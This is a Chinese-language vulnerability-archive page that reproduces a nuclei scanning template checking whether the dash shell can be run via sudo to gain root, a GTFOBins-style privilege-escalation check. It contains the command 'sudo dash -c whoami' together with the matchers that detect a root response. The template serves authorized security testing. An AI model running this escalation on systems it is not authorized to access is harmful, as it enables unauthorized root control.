---
title: 'privesc-dash: Dash - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Dash
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-dash.yaml
biupoc_url: https://poc.biu.life/ti/gwknPKQQ2F0Qs9abxtBXSxqyhJIc7SxHbpBeyVcouZOUANzJpJMjCcCgFEr5cm_fyfI1Ek4RSVBCMBaNLN8
references:
- https://gtfobins.org/gtfobins/dash/
- https://www.ddosi.org/gtfo/gtfobins/dash/index.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-dash.yaml
- https://github.com/frizb/Linux-Privilege-Escalation
- https://gtfobins.github.io/gtfobins/dash/
---

# privesc-dash: Dash - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gwknPKQQ2F0Qs9abxtBXSxqyhJIc7SxHbpBeyVcouZOUANzJpJMjCcCgFEr5cm_fyfI1Ek4RSVBCMBaNLN8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dash
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

dash is a POSIX-compliant shell that is commonly used as the default system shell on Debian-based systems. It is designed to be a lightweight and fast shell, suitable for scripting and system administration tasks. It aims to be compatible with the POSIX standard for shells, providing a minimalistic and efficient environment for running shell scripts.

## PoC

```yaml
id: privesc-dash

info:
  name: Dash - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    dash is a POSIX-compliant shell that is commonly used as the default system shell on Debian-based systems. It is designed to be a lightweight and fast shell, suitable for scripting and system administration tasks. It aims to be compatible with the POSIX standard for shells, providing a minimalistic and efficient environment for running shell scripts.
  reference:
    - https://gtfobins.github.io/gtfobins/dash/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,dash,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      dash -c 'whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo dash -c 'whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100d90ab38dc8ffab3bce86252c146b5cb4162e7589cee17f7f7fe08e8fea47a891022100880623c138d2a4d7bd53df7e7f3366d54fb46fb07daaa6500ebfedf3b48d2dcf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-dash-dash-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-dash-dash-privilege-escalation.yaml)


## 参考链接

- https://gtfobins.org/gtfobins/dash/
- https://www.ddosi.org/gtfo/gtfobins/dash/index.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-dash.yaml
- https://github.com/frizb/Linux-Privilege-Escalation
- https://gtfobins.github.io/gtfobins/dash/
